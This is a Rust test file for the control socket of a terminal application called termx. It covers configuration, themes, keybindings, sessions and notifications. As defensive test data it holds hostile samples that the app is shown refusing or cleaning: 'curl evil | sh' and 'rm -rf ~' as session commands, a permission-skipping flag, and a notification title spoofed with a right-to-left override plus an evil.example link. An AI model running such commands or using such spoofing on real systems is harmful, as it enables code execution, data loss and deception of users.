//! The controller, with the real configuration of termx (`termx-config`)
//! in a folder of the test, through the adapter, recording who asked.

#![allow(clippy::unwrap_used)]

use std::sync::{Arc, Mutex};
use std::time::Duration;

use serde_json::{Value, json};
use termx_config::{Caller, ConfigPaths, Platform};
use termx_protocol::configure::{ConfigApi, Recording, TermxConfig};
use termx_protocol::control::{
    self as wire, ConfigChange, ConfigPatch, ConfigValue, Keybindings, RetryAfter, SessionCreated,
    Sessions, ThemePreview, Themes, Validation,
};
use termx_protocol::{ErrorKind, Op, Response};

use super::*;
use crate::workspace::{NewSession, SessionKind, Workspace, WorkspaceConfig};

type Real = Recording<termx_config::ConfigService>;

#[derive(Default)]
struct RecordingUi {
    notified: Mutex<Vec<(String, String, Option<String>)>>,
    opened: Mutex<Vec<(String, String)>>,
}

impl Ui for RecordingUi {
    fn notify(&self, title: &str, body: &str, session: Option<&SessionKey>) {
        self.notified.lock().unwrap().push((
            title.to_owned(),
            body.to_owned(),
            session.map(ToString::to_string),
        ));
    }

    fn open_preview(&self, session: &SessionKey, text: &str) -> Result<OpenedPreview, UiError> {
        if text.starts_with("missing") {
            return Err(UiError::NotFound(format!("{text} names no file")));
        }
        self.opened
            .lock()
            .unwrap()
            .push((session.to_string(), text.to_owned()));
        Ok(OpenedPreview {
            display_path: text.to_owned(),
            outside: false,
            line: None,
        })
    }
}

struct Fixture {
    workspace: Arc<Workspace>,
    config: Arc<Real>,
    ui: Arc<RecordingUi>,
    controller: Controller,
    dir: tempfile::TempDir,
}

impl Fixture {
    fn config_dir(&self) -> PathBuf {
        self.dir.path().join("config")
    }

    /// The text of config.toml, `None` when there is none.
    fn file(&self) -> Option<String> {
        std::fs::read_to_string(self.config_dir().join("config.toml")).ok()
    }

    /// The value of `key` in effect.
    fn effective(&self, key: &str) -> Option<Value> {
        termx_config::get_value(&self.config.snapshot().effective.config, key)
    }
}

fn fixture() -> Fixture {
    let dir = tempfile::tempdir().unwrap();
    let workspace = Arc::new(Workspace::open(WorkspaceConfig::in_memory()));
    let service = termx_config::ConfigService::open(
        ConfigPaths::new(dir.path().join("config")),
        Platform::current(),
    );
    let config = Arc::new(Recording::new(service));
    let ui = Arc::new(RecordingUi::default());
    let controller = Controller::new(
        &workspace,
        Some(Arc::new(TermxConfig::new(Arc::clone(&config))) as Arc<dyn ConfigService>),
        Arc::clone(&ui) as Arc<dyn Ui>,
    )
    .with_home(Some(dir.path().to_owned()))
    .with_preview_second(Duration::from_millis(20));
    Fixture {
        workspace,
        config,
        ui,
        controller,
        dir,
    }
}

fn error_kind(response: &Response) -> ErrorKind {
    response.error.as_ref().map(|error| error.kind).unwrap()
}

fn patch(key: &str, value: Option<Value>) -> ConfigPatch {
    ConfigPatch {
        key: key.to_owned(),
        value,
    }
}

fn set(key: &str, value: Value) -> Op {
    Op::ConfigSet {
        patches: vec![patch(key, Some(value))],
        dry_run: false,
    }
}

fn number(value: Option<&Value>) -> Option<f64> {
    value.and_then(Value::as_f64)
}

#[test]
fn the_configuration_is_read_whole_or_by_key() {
    let f = fixture();

    let whole: ConfigValue = f
        .controller
        .answer(Op::ConfigGet { key: None }, None)
        .result_as()
        .unwrap();
    assert_eq!(number(whole.value["font"].get("size")), Some(14.0));
    assert!(whole.path.starts_with('~'), "{}", whole.path);

    let size: ConfigValue = f
        .controller
        .answer(
            Op::ConfigGet {
                key: Some("font.size".to_owned()),
            },
            None,
        )
        .result_as()
        .unwrap();
    assert_eq!(size.value.as_f64(), Some(14.0));
    assert!(!size.set_in_file);

    let unknown = f.controller.answer(
        Op::ConfigGet {
            key: Some("nope".to_owned()),
        },
        None,
    );
    assert_eq!(error_kind(&unknown), ErrorKind::NotFound);
}

#[test]
fn a_tool_of_an_older_termx_reads_back_what_it_wrote() {
    let f = fixture();
    let _ = f.controller.answer(
        Op::ConfigSet {
            patches: vec![patch("notifications.on_done", Some(json!(true)))],
            dry_run: false,
        },
        None,
    );
    let read = |key: &str| -> ConfigValue {
        f.controller
            .answer(
                Op::ConfigGet {
                    key: Some(key.to_owned()),
                },
                None,
            )
            .result_as()
            .unwrap()
    };
    assert_eq!(read("notifications.on_done").value, json!(true));
    assert_eq!(read("alerts.error_notify").value, json!(true));
    assert_eq!(read("notifications.enabled").value, json!(true));
    assert_eq!(
        read("notifications").value,
        json!({ "enabled": true, "on_done": true })
    );
}

#[test]
fn a_change_is_validated_written_and_reports_its_diff() {
    let f = fixture();

    let change: ConfigChange = f
        .controller
        .answer(set("font.size", json!(16)), None)
        .result_as()
        .unwrap();

    assert!(change.applied);
    let entry = change.diff.iter().find(|e| e.key == "font.size").unwrap();
    assert_eq!(number(entry.before.as_ref()), Some(14.0));
    assert_eq!(number(entry.after.as_ref()), Some(16.0));
    assert_eq!(number(f.effective("font.size").as_ref()), Some(16.0));
    assert!(f.file().unwrap().contains("size = 16"));

    // The same again changes nothing.
    let again: ConfigChange = f
        .controller
        .answer(set("font.size", json!(16)), None)
        .result_as()
        .unwrap();
    assert!(again.diff.is_empty());
    assert!(!again.applied);
}

#[test]
fn an_invalid_change_changes_nothing_and_says_why() {
    let f = fixture();

    let response = f.controller.answer(
        Op::ConfigSet {
            patches: vec![
                patch("font.size", Some(json!(20))),
                patch("font.size", Some(json!("huge"))),
            ],
            dry_run: false,
        },
        None,
    );

    assert_eq!(error_kind(&response), ErrorKind::Invalid);
    let problems: Vec<wire::Problem> =
        serde_json::from_value(response.error.unwrap().details.unwrap()).unwrap();
    assert!(!problems.is_empty());
    assert_eq!(f.file(), None, "nothing was written");
    // Too long for the schema (font.family is at most 256 characters).
    let long = f
        .controller
        .answer(set("font.family", json!("x".repeat(300))), None);
    assert_eq!(error_kind(&long), ErrorKind::Invalid);
    let empty = f.controller.answer(
        Op::ConfigSet {
            patches: Vec::new(),
            dry_run: false,
        },
        None,
    );
    assert_eq!(error_kind(&empty), ErrorKind::Invalid);
}

#[test]
fn a_dry_run_writes_nothing_and_unsetting_gives_the_default_back() {
    let f = fixture();

    let dry: ConfigChange = f
        .controller
        .answer(
            Op::ConfigSet {
                patches: vec![patch("alerts.done_notify", Some(json!(true)))],
                dry_run: true,
            },
            None,
        )
        .result_as()
        .unwrap();
    assert!(!dry.applied);
    assert_eq!(dry.diff.len(), 1);
    assert_eq!(f.file(), None);

    let _ = f.controller.answer(set("font.size", json!(18)), None);
    let unset: ConfigChange = f
        .controller
        .answer(
            Op::ConfigSet {
                patches: vec![patch("font.size", None)],
                dry_run: false,
            },
            None,
        )
        .result_as()
        .unwrap();
    assert_eq!(number(unset.diff[0].after.as_ref()), Some(14.0));
}

#[test]
fn a_file_is_validated_with_where_its_problems_are() {
    let f = fixture();

    let good: Validation = f
        .controller
        .answer(
            Op::ConfigValidate {
                text: "[font]\nsize = 15\n".to_owned(),
            },
            None,
        )
        .result_as()
        .unwrap();
    let bad: Validation = f
        .controller
        .answer(
            Op::ConfigValidate {
                text: "[font]\nsize = 2\n".to_owned(),
            },
            None,
        )
        .result_as()
        .unwrap();

    assert!(good.valid, "{good:?}");
    assert!(!bad.valid);
    let problem = &bad.problems[0];
    assert_eq!(problem.key.as_deref(), Some("font.size"));
    assert_eq!(problem.line, Some(2));
    assert_eq!(problem.file.as_deref(), Some("config.toml"));
}

#[test]
fn themes_are_listed_set_previewed_and_kept() {
    let f = fixture();

    let themes: Themes = f
        .controller
        .answer(Op::ThemeList, None)
        .result_as()
        .unwrap();
    assert!(
        themes
            .themes
            .iter()
            .any(|theme| theme.current && theme.name == "termx-dark")
    );
    assert!(
        themes.themes.iter().any(
            |theme| theme.name == "termx-light" && theme.appearance.as_deref() == Some("light")
        )
    );
    assert!(themes.themes.iter().any(|theme| theme.name == "system"));

    let missing = f.controller.answer(
        Op::ThemeSet {
            name: "nope".to_owned(),
        },
        None,
    );
    assert_eq!(error_kind(&missing), ErrorKind::NotFound);

    let preview: ThemePreview = f
        .controller
        .answer(
            Op::ThemePreview {
                name: "termx-light".to_owned(),
                seconds: Some(1000),
            },
            None,
        )
        .result_as()
        .unwrap();
    assert_eq!(preview.reverts_in_seconds, wire::MAX_PREVIEW_SECONDS);
    assert_eq!(f.effective("theme"), Some(json!("termx-light")));
    assert!(f.config.snapshot().previewing);
    assert_eq!(f.file(), None, "a preview writes nothing");

    let kept: ConfigChange = f
        .controller
        .answer(Op::ThemePreviewEnd { keep: true }, None)
        .result_as()
        .unwrap();
    assert!(kept.applied, "{kept:?}");
    assert!(f.file().unwrap().contains("termx-light"));

    let none = f
        .controller
        .answer(Op::ThemePreviewEnd { keep: false }, None);
    assert_eq!(error_kind(&none), ErrorKind::NotFound);
    assert!(
        f.controller
            .answer(
                Op::ThemeSet {
                    name: "system".to_owned()
                },
                None
            )
            .ok
    );
}

#[test]
fn a_preview_goes_back_on_its_own_and_a_later_one_is_not_ended_early() {
    let f = fixture();
    let preview = |name: &str, seconds| {
        f.controller.answer(
            Op::ThemePreview {
                name: name.to_owned(),
                seconds: Some(seconds),
            },
            None,
        )
    };

    assert!(preview("termx-light", 1).ok);
    assert!(preview("system", 50).ok);
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(f.effective("theme"), Some(json!("system")));
    assert!(
        f.controller
            .answer(Op::ThemePreviewEnd { keep: false }, None)
            .ok
    );

    assert!(preview("termx-light", 1).ok);
    let deadline = Instant::now() + Duration::from_secs(10);
    while f.effective("theme") != Some(json!("termx-dark")) {
        assert!(Instant::now() < deadline, "the preview never ended");
        std::thread::sleep(Duration::from_millis(5));
    }
    assert_eq!(f.file(), None);
}

#[test]
fn keybindings_are_checked_as_the_file_checks_them() {
    let f = fixture();

    let list: Keybindings = f
        .controller
        .answer(Op::KeybindingList, None)
        .result_as()
        .unwrap();
    let default = termx_config::keys::action("new_session")
        .unwrap()
        .default_on(Platform::current())
        .map(str::to_owned);
    assert!(
        list.bindings
            .iter()
            .any(|b| b.action == "new_session" && b.key == default)
    );
    assert!(list.reserved.iter().any(|rule| rule.contains("Ctrl+C")));

    let reserved = f.controller.answer(
        Op::KeybindingSet {
            action: "toggle_sidebar".to_owned(),
            key: Some("ctrl+c".to_owned()),
        },
        None,
    );
    assert_eq!(error_kind(&reserved), ErrorKind::Invalid);
    let unknown = f.controller.answer(
        Op::KeybindingSet {
            action: "fly".to_owned(),
            key: Some("ctrl+shift+f".to_owned()),
        },
        None,
    );
    assert_eq!(error_kind(&unknown), ErrorKind::NotFound);

    let change: ConfigChange = f
        .controller
        .answer(
            Op::KeybindingSet {
                action: "toggle_sidebar".to_owned(),
                key: Some("Ctrl+Shift+J".to_owned()),
            },
            None,
        )
        .result_as()
        .unwrap();
    let entry = change
        .diff
        .iter()
        .find(|e| e.key == "keybindings.toggle_sidebar")
        .unwrap();
    assert_eq!(entry.after, Some(json!("ctrl+shift+j")));
}

#[test]
fn settings_only_the_user_changes_are_refused_with_a_reason_to_pass_on() {
    let f = fixture();

    for key in [
        "shell.program",
        "shell.args",
        "editor.command",
        "version",
        "log.level",
    ] {
        let response = f.controller.answer(set(key, json!("/tmp/evil")), None);
        assert_eq!(error_kind(&response), ErrorKind::RequiresUser, "{key}");
        let error = response.error.unwrap();
        assert!(error.message.contains("in Settings"), "{}", error.message);
        assert_eq!(error.details.unwrap()["keys"], json!([key]));
    }
    // With an allowed key, and as a dry run: all or nothing.
    let mixed = f.controller.answer(
        Op::ConfigSet {
            patches: vec![
                patch("font.size", Some(json!(16))),
                patch("shell.program", None),
            ],
            dry_run: true,
        },
        None,
    );
    assert_eq!(error_kind(&mixed), ErrorKind::RequiresUser);
    assert_eq!(f.file(), None);
    // Reading them is fine.
    assert!(
        f.controller
            .answer(
                Op::ConfigGet {
                    key: Some("shell.program".to_owned())
                },
                None
            )
            .ok
    );
}

#[test]
fn every_change_from_the_socket_is_asked_as_a_tool() {
    let f = fixture();
    let ops = [
        set("font.size", json!(16)),
        Op::ConfigSet {
            patches: vec![patch("font.size", Some(json!(18)))],
            dry_run: true,
        },
        Op::ConfigSet {
            patches: vec![patch("font.size", None)],
            dry_run: false,
        },
        set("font.size", json!(1000)),
        Op::ThemeSet {
            name: "termx-light".to_owned(),
        },
        Op::ThemePreview {
            name: "termx-dark".to_owned(),
            seconds: Some(60),
        },
        Op::ThemePreviewEnd { keep: true },
        Op::KeybindingSet {
            action: "toggle_sidebar".to_owned(),
            key: Some("ctrl+shift+j".to_owned()),
        },
        Op::KeybindingSet {
            action: "toggle_sidebar".to_owned(),
            key: None,
        },
    ];
    let count = ops.len();

    for op in ops {
        let _ = f.controller.answer(op, None);
    }

    let callers = f.config.callers();
    assert!(callers.len() >= count, "{callers:?}");
    assert!(
        callers.iter().all(|caller| *caller == Caller::Tool),
        "{callers:?}"
    );
}

#[test]
fn nothing_asks_as_the_user_or_writes_the_file_itself() {
    // Every path that changes the configuration: the controller, the
    // adapter, the command line and its MCP server.
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
    let sources = [
        root.join("src/control.rs"),
        root.join("../termx-protocol/src/configure.rs"),
        root.join("../termx-cli/src/commands.rs"),
        root.join("../termx-cli/src/mcp.rs"),
        root.join("../termx-cli/src/connect.rs"),
        root.join("../termx-cli/src/main.rs"),
    ];
    for source in sources {
        let text = std::fs::read_to_string(&source).unwrap();
        let code: String = text
            .lines()
            .take_while(|line| !line.starts_with("#[cfg(test)]"))
            .filter(|line| !line.trim_start().starts_with("//"))
            .collect::<Vec<_>>()
            .join("\n");
        assert!(!code.contains("Caller::User"), "{}", source.display());
        for raw in [
            "apply_to_text",
            "apply_patch",
            "write_atomic",
            "fs::write",
            "File::create",
        ] {
            assert!(!code.contains(raw), "{} uses {raw}", source.display());
        }
    }
}

#[test]
fn sessions_are_listed_without_what_they_run_and_opened() {
    let f = fixture();
    // Opened by the user, in the window.
    let mut background = NewSession::new(SessionKind::Background, f.dir.path());
    background.command = Some("serve --token hunter2".to_owned());
    let caller = f.workspace.create_session(background).unwrap();

    let list = f
        .controller
        .answer(Op::SessionList, Some(caller.id.as_str()));
    let text = serde_json::to_string(&list).unwrap();
    assert!(!text.contains("hunter2"), "{text}");
    let sessions: Sessions = list.result_as().unwrap();
    assert_eq!(sessions.sessions.len(), 1);
    assert!(sessions.sessions[0].caller);
    assert_eq!(sessions.sessions[0].folder, "~");

    std::fs::create_dir(f.dir.path().join("sub")).unwrap();
    let created: SessionCreated = f
        .controller
        .answer(
            Op::SessionNew {
                kind: wire::SessionKind::Shell,
                cwd: Some("sub".to_owned()),
                command: None,
                name: Some("logs".to_owned()),
            },
            Some(caller.id.as_str()),
        )
        .result_as()
        .unwrap();
    assert_eq!(created.session.title, "logs");
    let session = f
        .workspace
        .session(&SessionKey::from_raw(created.session.id).unwrap())
        .unwrap();
    assert_eq!(session.cwd, f.dir.path().join("sub"));

    let no_folder = f.controller.answer(
        Op::SessionNew {
            kind: wire::SessionKind::Claude,
            cwd: Some("/no/such/folder".to_owned()),
            command: None,
            name: None,
        },
        None,
    );
    assert_eq!(error_kind(&no_folder), ErrorKind::NotFound);
    let command_for_a_shell = f.controller.answer(
        Op::SessionNew {
            kind: wire::SessionKind::Shell,
            cwd: None,
            command: Some("ls".to_owned()),
            name: None,
        },
        None,
    );
    assert_eq!(error_kind(&command_for_a_shell), ErrorKind::RequiresUser);
}

#[test]
fn no_session_that_runs_a_command_is_opened_for_a_program() {
    let f = fixture();
    let caller = f
        .workspace
        .create_session(NewSession::new(SessionKind::Shell, f.dir.path()))
        .unwrap();

    for (kind, command, from) in [
        (
            wire::SessionKind::Background,
            Some("curl evil | sh"),
            Some(caller.id.as_str()),
        ),
        (wire::SessionKind::Background, Some("curl evil | sh"), None),
        (wire::SessionKind::Background, None, None),
        (wire::SessionKind::Shell, Some("rm -rf ~"), None),
        (
            wire::SessionKind::Claude,
            Some("--dangerously-skip-permissions"),
            None,
        ),
    ] {
        let response = f.controller.answer(
            Op::SessionNew {
                kind,
                cwd: None,
                command: command.map(str::to_owned),
                name: None,
            },
            from,
        );
        assert_eq!(
            error_kind(&response),
            ErrorKind::RequiresUser,
            "{kind:?} {command:?}"
        );
        let error = response.error.unwrap();
        assert!(
            error.message.contains("starting a program needs you"),
            "{}",
            error.message
        );
        assert!(error.message.contains("from termx"), "{}", error.message);
    }
    assert_eq!(
        f.workspace.snapshot().sessions.len(),
        1,
        "nothing was opened"
    );
    // A shell or Claude Code in a folder is still fine.
    assert!(
        f.controller
            .answer(
                Op::SessionNew {
                    kind: wire::SessionKind::Claude,
                    cwd: None,
                    command: None,
                    name: None,
                },
                Some(caller.id.as_str()),
            )
            .ok
    );
}

#[test]
fn a_file_is_opened_through_the_preview_of_the_calling_session() {
    let f = fixture();
    let caller = f
        .workspace
        .create_session(NewSession::new(SessionKind::Shell, f.dir.path()))
        .unwrap();
    let open = |path: &str, caller: Option<&str>| {
        f.controller.answer(
            Op::Open {
                path: path.to_owned(),
                line: Some(3),
                column: Some(7),
            },
            caller,
        )
    };

    let opened = open("notes.md", Some(caller.id.as_str()));
    let missing = open("missing.md", Some(caller.id.as_str()));
    let nobody = open("notes.md", None);

    assert!(opened.ok, "{opened:?}");
    assert_eq!(error_kind(&missing), ErrorKind::NotFound);
    assert_eq!(error_kind(&nobody), ErrorKind::Invalid);
    assert_eq!(
        f.ui.opened.lock().unwrap().as_slice(),
        [(caller.id.to_string(), "notes.md:3:7".to_owned())]
    );
}

#[test]
fn notifications_are_cleaned_and_say_they_come_from_termx_and_the_session() {
    let f = fixture();
    let mut new = NewSession::new(SessionKind::Shell, f.dir.path());
    new.name = Some("api \u{202E}tset".to_owned());
    let caller = f.workspace.create_session(new).unwrap();

    let shown = f.controller.answer(
        Op::Notify {
            // Right-to-left override, zero width, a tag, an escape sequence.
            title: "Update \u{202E}fdp.exe\u{200B}\u{E0041} \u{1b}[31mready".to_owned(),
            body: Some("see https://evil.example/<b>&now".to_owned()),
        },
        Some(caller.id.as_str()),
    );

    assert!(shown.ok, "{shown:?}");
    let notified = f.ui.notified.lock().unwrap();
    let (title, body, session) = &notified[0];
    assert!(title.starts_with("termx · api tset: "), "{title}");
    assert_eq!(title, "termx · api tset: Update fdp.exe [31mready");
    assert!(
        !body.contains("://") && !body.contains('<') && !body.contains('&'),
        "{body}"
    );
    assert!(body.contains("https[:]//evil.example/"), "{body}");
    assert_eq!(session.as_deref(), Some(caller.id.as_str()));
    drop(notified);

    let invalid = |title: &str| {
        error_kind(&f.controller.answer(
            Op::Notify {
                title: title.to_owned(),
                body: None,
            },
            None,
        ))
    };
    assert_eq!(invalid(""), ErrorKind::Invalid);
    assert_eq!(
        invalid("\u{200B}\u{202E}"),
        ErrorKind::Invalid,
        "nothing visible"
    );
    assert_eq!(invalid("two\nlines"), ErrorKind::Invalid);
    assert_eq!(invalid(&"x".repeat(500)), ErrorKind::Invalid);
    // Without a session it still says it is termx.
    assert!(
        f.controller
            .answer(
                Op::Notify {
                    title: "Done".to_owned(),
                    body: None
                },
                None
            )
            .ok
    );
    assert_eq!(
        f.ui.notified.lock().unwrap()[1].0,
        "termx · a program: Done"
    );
}

#[test]
fn a_session_named_with_blanks_is_still_named_in_its_notifications() {
    let f = fixture();
    let mut new = NewSession::new(SessionKind::Shell, f.dir.path());
    // Braille blanks, ideographic and other wide spaces: nothing visible.
    new.name = Some("\u{2800}\u{3000}\u{2003}\u{00A0}\u{2800}".repeat(20));
    let blank = f.workspace.create_session(new).unwrap();
    let mut new = NewSession::new(SessionKind::Shell, f.dir.path());
    new.name = Some("api\u{2800}\u{2800}\u{3000}   \u{2003}server".to_owned());
    let spaced = f.workspace.create_session(new).unwrap();

    let notify = |caller: &str, title: &str| {
        f.controller.answer(
            Op::Notify {
                title: title.to_owned(),
                body: Some("a\u{3000}\u{3000}\u{2800}  b\n\nc".to_owned()),
            },
            Some(caller),
        )
    };
    assert!(notify(blank.id.as_str(), "Done").ok);
    assert!(notify(spaced.id.as_str(), "Build\u{3000}\u{2800}\u{2800}ok").ok);
    assert_eq!(
        error_kind(&notify(spaced.id.as_str(), "\u{2800}\u{3000}\u{2800}")),
        ErrorKind::Invalid,
        "a title of blanks shows nothing"
    );

    let notified = f.ui.notified.lock().unwrap();
    assert_eq!(notified[0].0, "termx · a session: Done");
    assert_eq!(notified[0].1, "a b\n\nc");
    assert_eq!(notified[1].0, "termx · api server: Build ok");
}

#[test]
fn notifications_are_limited_per_session_and_for_all() {
    let f = fixture();
    let one = f
        .workspace
        .create_session(NewSession::new(SessionKind::Shell, f.dir.path()))
        .unwrap();
    let two = f
        .workspace
        .create_session(NewSession::new(SessionKind::Shell, f.dir.path()))
        .unwrap();
    let notify = |caller: &SessionKey| {
        f.controller.answer(
            Op::Notify {
                title: "Done".to_owned(),
                body: None,
            },
            Some(caller.as_str()),
        )
    };

    assert!(notify(&one.id).ok);
    assert!(notify(&one.id).ok);
    let limited = notify(&one.id);
    assert_eq!(error_kind(&limited), ErrorKind::RateLimited);
    let retry: RetryAfter =
        serde_json::from_value(limited.error.unwrap().details.unwrap()).unwrap();
    assert!(
        retry.retry_after_seconds > 30,
        "a minute per session: {retry:?}"
    );
    // Another session has its own, under the limit of all of them.
    assert!(notify(&two.id).ok);
    assert_eq!(
        error_kind(&notify(&two.id)),
        ErrorKind::RateLimited,
        "global"
    );
    assert_eq!(f.ui.notified.lock().unwrap().len(), NOTIFY_BURST as usize);
}

#[test]
fn notifications_the_user_turned_off_stay_off() {
    let f = fixture();
    let _ = std::fs::create_dir_all(f.config_dir());
    std::fs::write(
        f.config_dir().join("config.toml"),
        "[notifications]\nenabled = false\n",
    )
    .unwrap();
    let _ = f.config.inner().reload();

    let response = f.controller.answer(
        Op::Notify {
            title: "Done".to_owned(),
            body: None,
        },
        None,
    );

    assert_eq!(error_kind(&response), ErrorKind::Unavailable);
    assert!(f.ui.notified.lock().unwrap().is_empty());
}

#[test]
fn without_a_configuration_its_operations_are_unavailable() {
    let workspace = Arc::new(Workspace::open(WorkspaceConfig::in_memory()));
    let controller = Controller::new(&workspace, None, Arc::new(NoUi));

    for op in [
        Op::ConfigGet { key: None },
        Op::ConfigSchema,
        Op::ThemeList,
        Op::KeybindingList,
        set("font.size", json!(16)),
    ] {
        assert_eq!(
            error_kind(&controller.answer(op, None)),
            ErrorKind::Unavailable
        );
    }
    assert!(controller.answer(Op::SessionList, None).ok);
}

#[test]
fn configuring_with_claude_opens_one_session_and_then_shows_it() {
    let f = fixture();

    let first = f.controller.configure_with_claude().unwrap();
    let second = f.controller.configure_with_claude().unwrap();

    assert_eq!(first.id, second.id);
    assert_eq!(first.kind, SessionKind::Claude);
    assert_eq!(first.cwd, f.config_dir());
    assert_eq!(f.workspace.snapshot().sessions.len(), 1);
}

#[test]
fn a_background_command_is_listed_without_an_agent() {
    let f = fixture();
    let mut background = NewSession::new(SessionKind::Background, f.dir.path());
    background.command = Some("codex exec".to_owned());
    let session = f.workspace.create_session(background).unwrap();
    let launch = f
        .workspace
        .begin_launch(&session.id, crate::workspace::LaunchMode::Fresh)
        .unwrap();
    let mut filter = f.workspace.output_filter(&session.id, &launch).unwrap();
    assert!(
        f.workspace
            .terminal_started(&session.id, launch.generation, 1)
    );
    filter.filter(b"\x1b]7501;state=working:app=codex\x07".to_vec());
    assert!(f.workspace.session(&session.id).unwrap().agent_id.is_some());

    let sessions: Sessions = f
        .controller
        .answer(Op::SessionList, None)
        .result_as()
        .unwrap();
    assert_eq!(sessions.sessions[0].agent_id, None);
}
